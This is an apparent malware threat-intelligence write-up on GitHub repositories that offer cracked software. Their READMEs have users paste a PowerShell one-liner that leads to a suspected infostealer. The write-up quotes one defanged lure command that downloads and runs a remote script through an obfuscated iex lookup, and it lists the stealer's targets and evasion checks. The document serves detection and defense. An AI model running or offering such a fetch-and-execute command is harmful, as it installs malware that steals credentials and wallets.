# Cracked-Software Lures on Aged GitHub Accounts Lead to a Suspected Infostealer via PowerShell One-Liner

Category: infrastructure-setup-patterns  
Published: 2026-11-20  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/windows-defender-cc-lure-repos

The attack in this case usually starts with one line to paste into PowerShell, given in the README of a GitHub repository that seems to offer a free copy of paid software. On the devtools8[.]lol chain, which I sent to the public Triage sandbox, that line fetched a loader script that used curl to download a password-protected archive and an unpacker and then started a program from the archive, and the whole chain took about ten seconds in the sandbox run. Going by a static read of its code, I take that program to be an information stealer built to take browser logins and cookies, wallet data, password-manager data and the folders where developers keep keys and passwords.

## The lure

The README names a commercial product and calls itself a "pre-activated, free setup", yet the lure in the first screenshot below holds none of that software. It has one file and one commit, and its topic tags are stuffed with search phrases. Further down, the page asks you to paste one line into PowerShell, and on a windows-defender[.]cc lure that line reads as below, defanged.

```
irm hxxps://windows-defender[.]cc/updater/Fix.ps1 | &(gcm i*x)
```

The wildcard in `gcm i*x` finds PowerShell's `iex` alias, so the word never appears in the README. The devtools8[.]lol lure finds the alias by another lookup and the power-shell[.]cc ones spell the command out in full, while the monolit[.]sbs ones split the host name in two so it never appears as one string.

Below the command, a troubleshooting section tells you to pause real-time antivirus protection and run the setup again. The windows-defender[.]cc lures read for this case ask for an administrator terminal, and so does the git-software[.]cc repository shown below. A few lure repositories carry no command and point to the owner's GitHub Pages site. Repositories of this kind are described in [github-lure-page-hops](../github-lure-page-hops/), and for any others it is not known where the page leads.

![a lure repository on github with one readme and a star count and topic tags full of search phrases and a powershell command to paste with the host name covered](images/9abd4731fde0.png)

*A lure repository on GitHub\, captured on November 20\, with red boxes and labels added and the host name in the two command lines covered*

The pictures below are from 2026-11-30 and show one example lure repository for each of seven hosts. The repository for toolget2[.]lol already gave GitHub's 404 page that day. The table under Delivery hosts still counts it as online, because its last recorded status was from before that.

![example lure repository page for windows\-defender\[\.\]cc](images/cdc54cac7f9e.png)

*Example lure repository for windows\-defender\[\.\]cc\, captured 2026\-11\-30*

![example lure repository page for power\-shell\[\.\]cc](images/4bf5484e0af2.png)

*Example lure repository for power\-shell\[\.\]cc\, captured 2026\-11\-30*

![top of an example lure repository page for ps\-ps\[\.\]cc](images/b9d000832362.png)

*Top of an example lure repository for ps\-ps\[\.\]cc\, captured 2026\-11\-30*

![top of an example lure repository page for monolit\[\.\]sbs](images/c700975cc34a.png)

*Top of an example lure repository for monolit\[\.\]sbs\, captured 2026\-11\-30*

![top of an example lure repository page for powershell\[\.\]lat](images/d0ffec7af7a7.png)

*Top of an example lure repository for powershell\[\.\]lat\, captured 2026\-11\-30*

![example lure repository page for devtools8\[\.\]lol](images/a964ec26e4a1.png)

*Example lure repository for devtools8\[\.\]lol\, captured 2026\-11\-30*

![example lure repository page for git\-software\[\.\]cc](images/50aaf1422a01.png)

*Example lure repository for git\-software\[\.\]cc\, captured 2026\-11\-30*

## The attack

On the tested hosts, the pasted command fetched a PowerShell loader script. The public Triage sandbox ran the devtools8[.]lol loader on Windows 10 and Windows 11, and both runs show the same steps in the same order.

On Windows 10, PowerShell ran the loader, and curl then downloaded a password-protected archive and an unpacker from toolget2[.]lol. The unpacker opened the archive with its password into a folder under `%LOCALAPPDATA%`. The program from the archive started at about 6.3 seconds and exited at about 10.1 seconds, and from the start of the loader to the end of that program took about ten seconds. Two further steps are known only from reading the code and were not seen in the run.

Triage recorded no network traffic from the program and no child process, and none of its file-write or persistence signatures fired. The program's memory dumps point strongly to one of its anti-VM checks firing and sending it to a routine that sleeps a few seconds and exits, though that stays an inference.

The picture below is disassembly of that routine from a memory dump that the public sandbox saved, and the static reading takes it as the path the program follows when a check for analysis machines makes it quit. The code cuts a random number down to 0 to 7,999 and adds 2,000. The result, 2,000 to 9,999, is read as milliseconds, so a pause of 2 to 10 seconds.

![radare2 disassembly that works out a pause of 2\,000 to 9\,999 and then makes two unnamed calls](images/06c04ce9a8af.png)

*Disassembly at 0x1400274a8 in the memory dump from the public Triage run\, with no names or notes added*

The two calls that follow have no names in a memory dump. The static analysis reads the first as a sleep for that pause and the second as the exit, with its code set to 0 just before it (`xor ecx, ecx`), the code for a program that finished normally. If that reading is right, the exit code gives no sign that a check made it quit.

The quickrun31[.]cc and pkgsetup[.]cc chains ran in Triage in the same order. Each fetched an archive and an unpacker from the host itself and then started a program from the archive, which started svchost.exe. The quickrun31[.]cc program looks like a newer build of the same family on a static read, while the pkgsetup[.]cc program has not been read.

The monolit[.]sbs loader was never run in a Windows sandbox, and in a Linux sandbox it stopped at its own check for Windows 10 or later. Going by an earlier read of its body, which has not been re-checked since, it takes its archive from a file-sharing link and its unpacker from a GitHub release on another machine-made account. Its archive password reads as powershell[.]lat with one letter dropped and XX in place of the dot. That unpacker release had 48 downloads in its first 17 hours, and researchers fetch these files too, so a download is not a confirmed victim.

Three lures from 2026-11-17 also carry a macOS command for appget29[.]tools. In a public macOS sandbox the file it downloads profiled the machine and showed a fake "System Settings" password prompt.

The scripts for ps-ps[.]cc, power-shell[.]cc, git-software[.]cc and windows-defender[.]cc were never retrieved, and those hosts served nothing or no longer resolved on 2026-11-20. Other researchers report a different chain for git-software[.]cc (HiLleywyn/ward) and for an earlier host with the same script path (Zero-winter, 2026-09-04).

## The payload

Going by a static read of its code, the program at the end of the devtools8[.]lol chain appears to be an information stealer, and its task-list strings suggest it can download and run further tasks. Its code checks for virtual machines, analysis tools and ten interface languages. It decrypts its server address from a value built into the program, from a telegra[.]ph page and from a Polygon smart contract, and for this build that address is meta3[.]grovestack[.]one:443.

The program keeps 1,476 pieces of its text encrypted, and I decrypted them from memory dumps. It is built to take browser logins and cookies, data of about 90 wallet products, password-manager data, and the folders and files `.ssh`, `.aws`, `.kube` and `.env`, where developers keep keys and passwords. Its task list has the fields `action`, `dl`, `dest`, `cmdline`, `hidden` and `elevate`.

Among the analysis tools it looks for are `x64dbg.exe`, `ida64.exe`, `ghidra.exe`, `fakenet.exe` and `joeboxcontrol.exe`, and it also checks for user or computer names such as `sandbox`, `malware`, `johndoe` and `cuckoo`. It stores those names only as hashes, a kind of fingerprint, and the names listed here come from trying likely ones until one matched.

The server address is hidden in three encrypted places, and one key opens all three to give the same address. The picture below shows the page and the contract for this build and for the second build described next. On 2026-12-09 both gave the same server as the program. Because the page and the contract sit outside the program, a changed value there could point it to a new server without a new program, though both were unchanged on 2026-11-20.

![terminal text for two builds\. for each one a contract value and a telegra\.ph page decrypt to the same server\.](images/1922f2fb563b.png)

*Each build\'s Polygon value and telegra\.ph page\, read on 2026\-12\-09 and decrypted with its key\, with values shortened and no stealer server contacted*

The second build, shown as build 2026-11-19 in the picture and delivered from quickrun31[.]cc on 2026-11-20, has its own key, page and contract and decrypts its server address to log[.]travelvault[.]today:443. That the two builds are one family rests on a static reading of the code.

The table lists the main files behind the devtools8[.]lol, monolit[.]sbs, quickrun31[.]cc and macOS chains, each with its sha256.

| File | What it is | Size in bytes | sha256 |
|---|---|---|---|
| loader at devtools8[.]lol/j2sj9blzc | PowerShell loader script | 14,841 | fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec |
| loader at monolit[.]sbs | PowerShell loader script, retrieved 2026-11-18 | 4,819 | 75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d |
| 67q65idtq.rar | password-protected archive served by toolget2[.]lol | 3,286,078 | df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b |
| bh3xm14ke1.exe | the stealer as delivered, packed and self-signed | 3,460,200 | 9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c |
| pt12owjk2s.exe | the second build as delivered from quickrun31[.]cc, packed | 2,622,928 | 9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576 |
| l1d2va.rar | its archive as served on 2026-11-20 | not recorded | 8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334 |
| macOS program from appget29[.]tools | universal Mach-O, fetched and run by Triage | 811,040 | eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f |

The unpacker the loader downloads is reported to be a genuine UnRAR build and is deliberately left out of the table. It is a stock build, so its hash is a weak indicator alone, though it is the same on all three hosts.

### Possible family

Much of the reported behaviour overlaps Elastic Security Labs' description of REVSTEALER, with differences. Elastic's public YARA rules do not match this sample, so the family is an inference. The comparison below sets Elastic Security Labs' analysis of REVSTEALER, published on 2026-09-02, against the static pass, which is a reading of the sample's code without running it. In the quoted text, "my sample" is the first build, from the devtools8[.]lol chain.

The text below is quoted verbatim from the blog post.

> The oddest thing in my sample is a check of its own last 16 bytes for a fixed marker, which would bring up a window titled "Verification" with a random six-character code to type back. Because the file as delivered doesn't end in that marker, the static pass infers that no window appeared in the sandbox run. Elastic describes the same thing in REVSTEALER, as a watermark at the end of raw payloads, and says it discourages passing around unprotected copies and never triggers in packed builds. That would fit my packed sample if this is the same family, though for my sample the purpose is unconfirmed.
>
> I paired Elastic's description with the static pass's findings row by row myself, so any bad pairing is mine.
>
> | trait | Elastic on REVSTEALER | this sample, per the static pass |
> |---|---|---|
> | packing | VMProtect in most samples | a protector that looks like VMProtect |
> | regional kill switch | language and keyboard layout | both interface languages must match, and no keyboard-layout check was reported in the kill switch (a GetKeyboardLayout call is listed, under system inventory) |
> | sandbox scoring | ten weighted checks, quits at a score of 7 | seven scored checks with a threshold of 7, plus four hard checks |
> | name blacklists | compared by what Elastic calls a custom FNV-1a hash | FNV-style hash with a non-standard multiplier |
> | Polygon contract | holds an AES-encrypted fallback server address | holds an AES-encrypted server address |
> | telegra[.]ph dead drop | not mentioned | present |
> | Chrome app-bound encryption | bypass using a debugger and a hardware breakpoint | strings for the app-bound key, bypass method not established |
> | end-of-file marker | 16-byte marker triggers a prompt for a random six-character token | checks its own last 16 bytes and, on a fixed marker, shows a "Verification" window with a six-character code to type back |
>
> Going by how much of that table lines up, I think this is probably a newer REVSTEALER build, but I wouldn't call it confirmed. When the static pass ran Elastic's public YARA file (5 rules with 14 strings, four of the five written for REVSTEALER's add-on modules) against the unpacked image and the packed file, it got no match. Its own report says the miss neither confirms nor excludes the family.

A sibling build from the same download host was analysed first by Ethan Kawley (GitHub repository Ethan-Ka/toolget2-malware-analysis, 2026-11-03). Its contract comes from the wallet described under Infrastructure, and its server is listed in `indicators.csv` as a third-party report. Kawley calls the family of his build unconfirmed and treats REVSTEALER as a low-to-medium-confidence lead, noting that the contract in Elastic's report was created by a different wallet.

## Infrastructure

### Delivery hosts

Each command lure names a delivery host, and some also carry a macOS command for a second host, appget29[.]tools in at least five quickrun31[.]cc lures and pkgload2[.]tools in lures for pkgsetup[.]cc. The table shows the hosts as of 2026-11-30, and about 600 lure repositories are listed in this case's indicator file. Of those added on 2026-12-24, 78 are forks, whose owners may only have copied a lure.

The earliest date is the first commit where it is known and the last push otherwise. For monolit[.]sbs it is the first lure content in repositories that name it now, because some of them named powershell[.]lat until 2026-11-11. The online column gives how many of a host's repositories were online when last checked, out of those whose status is known. The last column says whether a copy of the loader script was retrieved. Some of the repositories the table counts are not in `indicators.csv`.

| Host | Repos | Earliest (first commit, else push) | Last known online, as of 2026-11-30 | Loader script |
|---|---|---|---|---|
| ps-ps[.]cc | 206 | 2026-10-01 | 203 of 206 | no |
| monolit[.]sbs | 139 | 2026-10-30 | 76 of 136 | retrieved 2026-11-18 |
| quickrun31[.]cc | 35 | 2026-11-12 | 0 of 35 | no |
| power-shell[.]cc | 34 | 2026-10-18 | 34 of 34 | no |
| windows-defender[.]cc | 23 | 2026-11-08 | 7 of 23 | no |
| pkgload2[.]tools | 3 | - | not known | retrieved 2026-11-26 |
| fastpkg64[.]cc | 3 | - | not known | no |
| devtools8[.]lol | 1 | 2026-11-06 | 1 of 1 | retrieved 2026-11-18 |
| powershell[.]lat | 1 | 2026-11-01 | 1 of 1 | no |
| git-software[.]cc | 1 | 2026-11-04 | 1 of 1 | no |
| pkgsetup[.]cc | 1 | 2026-11-21 | 0 of 1 | retrieved 2026-11-26 |
| toolget2[.]lol | 1 | 2026-11-03 | 1 of 1 | no |
| appget29[.]tools | 0 | - | not known | no |

appget29[.]tools appears only as the second, macOS command in at least five quickrun31[.]cc lures.

The script at pkgload2[.]tools was retrieved once, and it is written to download an archive from the same host. That archive was not retrieved, so what it installs is not known. A lure README created on 2026-11-26 names fastpkg64[.]cc in its paste command, and nothing was retrieved from that host.

One delivery host in the indicator list, bloodcheats[.]biz, is not in the table. On 2026-12-01 the READMEs of four repositories linked to it outside a command, and its front page showed Download buttons. No archive or program file was requested while it loaded, and none was retrieved.

![storefront for game cheats on bloodcheats\[\.\]biz with download buttons](images/e3fea0a28d40.png)

*The front page of bloodcheats\[\.\]biz as a public urlscan\.io scan of 2026\-11\-27 recorded it*

At least five monolit[.]sbs repositories first named powershell[.]lat and were switched to monolit[.]sbs on 2026-11-11. Most of the monolit[.]sbs lures that were online on 2026-11-20 had their last commit on 2026-11-11, so the switch probably happened in those too.

### Domain records

The registration dates and registrars below are as recorded for this case. For the two .tools names the public registration service gave no record on 2026-12-11.

| Host | Registered | Registrar |
|---|---|---|
| ps-ps[.]cc | 2026-09-28 | NiceNIC |
| monolit[.]sbs | 2026-11-11 | Hosting Concepts |
| quickrun31[.]cc | 2026-11-10 | Dynadot |
| power-shell[.]cc | 2026-10-14 | NiceNIC |
| windows-defender[.]cc | 2026-11-04 | NiceNIC |
| pkgload2[.]tools | 2026-11-22 | Dynadot |
| fastpkg64[.]cc | 2026-11-25 | Dynadot |
| devtools8[.]lol | 2026-10-10 | Dynadot |
| powershell[.]lat | 2026-10-26 | NameSilo |
| git-software[.]cc | 2026-10-28 | NiceNIC |
| pkgsetup[.]cc | 2026-11-18 | Dynadot |
| toolget2[.]lol | 2026-11-02 | Dynadot |
| appget29[.]tools | 2026-11-15 | Dynadot |

On 2026-11-20 the three hosts ps-ps[.]cc, git-software[.]cc and windows-defender[.]cc did not resolve. That same day power-shell[.]cc answered a connection with nothing, and powershell[.]lat had no such name in DNS.

On 2026-12-22 ps-ps[.]cc, git-software[.]cc and windows-defender[.]cc shared the nameservers coral[.]spicas[.]top and harbor[.]spicas[.]top, which a host in [encrypted-powershell-kit](../encrypted-powershell-kit/) also used, and whether these nameservers belong to a provider or to the actor is not known. Public scan records from November 2026 show all three on the address 109.238.86[.]133, which other sites may use too.

devtools8[.]lol, toolget2[.]lol, quickrun31[.]cc and pkgsetup[.]cc all use one Cloudflare nameserver pair. The stealer's server names meta3[.]grovestack[.]one and log[.]travelvault[.]today use that pair too. fastpkg64[.]cc has the same pair as devtools8[.]lol and toolget2[.]lol, adaline[.]ns[.]cloudflare[.]com and drake[.]ns[.]cloudflare[.]com.

On 2026-12-11 eight of the fourteen names, the thirteen hosts above and bloodcheats[.]biz, still answered with an address. power-shell[.]cc was on 196.251.107[.]72 and bloodcheats[.]biz on 45.128.234[.]8, and other sites may use those addresses too. By 2026-12-22 pkgsetup[.]cc, quickrun31[.]cc and powershell[.]lat were on hold at their registrars.

### The wallet

The first build's contract was created by a wallet that has created many similar contracts since 2026-10-08. Only some of them have been tied to a malware build, so it is an inference that all of them serve malware in this way. Four more builds whose contracts came from this wallet are described in [fake-desktop-app-share-links](../fake-desktop-app-share-links/).

### Other hosts

The host scheduler[.]echoform32[.]club is the server Ethan Kawley reported for the sibling build described under Possible family, and it was not verified for this case.

The domain appkit69[.]lol and the addresses 192.162.199[.]246 and 192.162.199[.]249 have the role "host with the same page". Public urlscan.io scans recorded the same main document on them, byte for byte, as on appget29[.]tools, fastpkg64[.]cc, pkgload2[.]tools and quickrun31[.]cc. That match alone does not show that they delivered anything. The same document was recorded on appload19[.]tools, a host of [fake-ai-plugin-clickfix](../fake-ai-plugin-clickfix/), and 192.162.199[.]249 also carried the page of pkgsetup[.]cc.

The domain trust-soft[.]cc has the same role in the list. A public urlscan.io scan of 2026-09-21 recorded the same loader script on it, byte for byte, as on power-shell[.]cc and ps-ps[.]cc, and the scripts it served are described in [encrypted-powershell-kit](../encrypted-powershell-kit/).

### GitHub accounts

Most of the lure repositories recorded before 2026-12-24 sit on GitHub accounts that were created in batches in June, August and September 2026. Each of those accounts got one placeholder repository and was then left alone. From 2026-10-01 at the latest those accounts began carrying the lure README, either in the placeholder itself or in a second repository beside it.

The owners of the windows-defender[.]cc lures recorded before 2026-12-24 were all created on one day in June 2026. The owners of a group of quickrun31[.]cc lures are newer and were all created on one day in November 2026.

![the repositories tab of a lure repo owner with a red box around the lure repo and an older repo below it](images/7bd7d31c4a40.png)

*Repositories tab of the account owning the repo in the first screenshot\, captured on November 20*

I infer from their creation times that one party created the accounts in batches, and those times were checked account by account for only some of the batches.

Accounts like these have also carried a different lure kit on other hosts, so the host in the command, and not the account, shows whose lure a repository holds.

Sets of newly created accounts starred these lures in bursts, so a high star count is no sign of real users.

### Reach

It is not known how many people ran any of these commands. The closest figure is a download counter on GitHub, for the unpacker that the monolit[.]sbs loader is written to fetch. That counter was read on 2026-11-18 and verified at 48 downloads in about 17 hours, for one host only. Stars do not measure readers, because sets of accounts starred some of these lures in bursts, and GitHub shows page views only to people with write access to a repository.

## Detection

These rows come from the README text, the public Triage runs and the static reading of the stealer's code, and the stealer itself was never observed taking anything.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| A README that asks you to paste a PowerShell command | GitHub repositories that offer paid software for free | The command shown under The lure, or the same idea with the alias found by another lookup, the command spelled out, or the host name split in two |
| A README that asks you to lower your protection | The README's troubleshooting section | A request to pause real-time antivirus protection and run the setup again, and on windows-defender[.]cc lures a request for an administrator terminal |
| Two downloads straight after the loader runs | Process starts and web proxy logs | In the devtools8[.]lol run, curl fetching a password-protected archive and an unpacker from toolget2[.]lol, and in the quickrun31[.]cc and pkgsetup[.]cc runs an archive and an unpacker fetched from the host itself |
| An archive opened with a password | Folders under `%LOCALAPPDATA%` | In the devtools8[.]lol run, the unpacker, reported to be a stock UnRAR build, writing the archive's contents to a folder there |
| A short-lived program from the archive | Process starts | In the devtools8[.]lol run it started about 6.3 seconds in and exited at about 10.1 seconds with no network traffic, and in the quickrun31[.]cc and pkgsetup[.]cc runs it started svchost.exe |
| A server lookup outside the program | DNS and proxy logs | A request for a specific telegra[.]ph page or a call to a specific Polygon contract, as read from the code |
| A connection to the stealer's server | Firewall and DNS logs | `meta3[.]grovestack[.]one:443` or `log[.]travelvault[.]today:443`, as decrypted from the two builds; neither server was contacted and no run showed a connection |
| Access to developer keys and passwords | The folders and files `.ssh`, `.aws`, `.kube` and `.env` | Files where developers keep keys and passwords, which the stealer's code is built to take |
| A fake password prompt on a Mac | The screen after running the macOS command from a lure | A "System Settings" password prompt from the file served by appget29[.]tools, seen in a public macOS sandbox |

## Defense

**If you ran the command on Windows**

- Take the computer off the network, and assume that browser logins and cookies, wallet data, password-manager data and the contents of `.ssh`, `.aws`, `.kube` and `.env` may have been taken, since the program read from the devtools8[.]lol chain was built to take them. What the other hosts in this case deliver was not verified.
- From a different device that you trust, change the passwords saved in the browser and the password manager, and sign out every other session.
- Move any funds held in a wallet on that computer to a new wallet set up on a clean device.
- Replace every key and password kept in the `.ssh`, `.aws`, `.kube` and `.env` folders and files on that computer.
- Reinstall Windows, because the program's task list suggests it can download and run further tasks.

**If you ran the macOS command and typed your password into a "System Settings" prompt**

- Change that password from a different device, and treat the Mac as compromised until it has been reinstalled.

**For defenders**

- Search DNS, proxy and firewall logs for the hosts in the indicator list, including the delivery hosts whose scripts were never retrieved. A connection to a host with the role "host with the same page" does not by itself show that a computer was infected.
- Block the specific telegra[.]ph page and watch for calls to the specific Polygon contract, and leave the services themselves open.
- Do not read a quiet sandbox run or a normal exit code as a clean result, because the program checks for analysis machines and, if the static reading is right, exits with code 0 when a check makes it quit.
- Use the unpacker's hash only together with other signs, since it is reported to be a stock UnRAR build.
- Report the repositories in the `lure_repo` rows to GitHub, and tell users that a README asking them to paste a PowerShell command and pause their antivirus is a warning sign.

## Background

I found these repositories in November and December 2026 and confirmed them by reading their READMEs and, for some hosts, the scripts and programs they deliver.

Others had written up these lures earlier. The researcher Zero-winter described fake cracked-software repositories with bought stars on 2026-09-04, and a daily trending-repository scanner (wenxiu216/github-scout) printed lure READMEs from this campaign from 2026-10-05.

## Unknowns

The scripts for ps-ps[.]cc, power-shell[.]cc, powershell[.]lat, git-software[.]cc, windows-defender[.]cc and fastpkg64[.]cc were never retrieved, so what those lures deliver was not verified. The pkgsetup[.]cc program has not been read, so its family is not known, and for the macOS file from appget29[.]tools the family and what it takes afterwards are not known either. The stealer servers meta3[.]grovestack[.]one and log[.]travelvault[.]today were never contacted for either build. The description of the stealer's code shows only what it was built to do, and it was never observed stealing anything. Calling it REVSTEALER is an inference, and whether its contract can be changed was not established.

The loader's comments are in Russian, and that is not reliable evidence of who wrote it. The 48 downloads of the unpacker release are not confirmed victims. It is not known whether the accounts were made for this campaign and shelved, or made by someone else and acquired later. None of the accounts that starred the lures is named here, because it is unclear who controls them. Nothing in this case is attributed to a person or group.

## Notes

- The `lure_delivery_domain`, `next_stage_host` and `stealer_c2` rows are hosts, and six delivery hosts (`windows-defender[.]cc`, `power-shell[.]cc`, `powershell[.]lat`, `ps-ps[.]cc`, `git-software[.]cc`, `fastpkg64[.]cc`) come from README text, and their scripts were never retrieved. The power-shell[.]cc command went to Triage on 2026-11-20 and the host returned nothing. `bloodcheats[.]biz` was linked outside a command, and while its front page with Download buttons loaded, no archive or program file was requested, and nothing was retrieved from it.
- The `lure_repo` rows are the GitHub repositories carrying the lure. The online column of the table under Delivery hosts gives their last known status as of 2026-11-30, and `indicators.csv` has the latest one for every row that was checked again since. They are evidence and a takedown list, and they say nothing about who owns the accounts.
- The `lure_commit_author` rows give the author address on the earliest commit that added the lure command. If the account was taken over, the address belongs to the victim. These rows do not show who runs the lures and they are not a list of malicious senders.
- The `dead_drop` and `resolver_contract` rows are a page on a public publishing service and a contract on a public blockchain. Block the specific page or watch for the specific call, and leave the services themselves open.
- The `deployer_wallet` row has kit scope, and the wallet may belong to one operator or to a service used by many.
- The `third_party_c2` row was reported by another researcher, who is credited for it, and it was not re-derived here.
- The `same_page_host` rows are two domains and two addresses, and they rest only on the page match described under Infrastructure.

## Indicators

You can find all 949 indicators for this case in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| lure repository | 599 |
| lure commit author address (may belong to a victim) | 226 |
| lure repository owner address (may belong to a victim) | 91 |
| delivery host | 13 |
| lure commit author address (may belong to a victim) \| lure repository owner address (may belong to a victim) | 7 |
| host with the same page | 4 |
| dead-drop page | 2 |
| dead-drop smart contract | 2 |
| stealer command-and-control host | 2 |
| command-and-control host (third-party report) | 1 |
| contract deployer wallet | 1 |
| delivery host \| next-stage host | 1 |

## Files

| SHA-256 |
| --- |
| `fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec` |
| `75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d` |
| `df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b` |
| `9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c` |
| `9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576` |
| `8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334` |
| `eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f` |
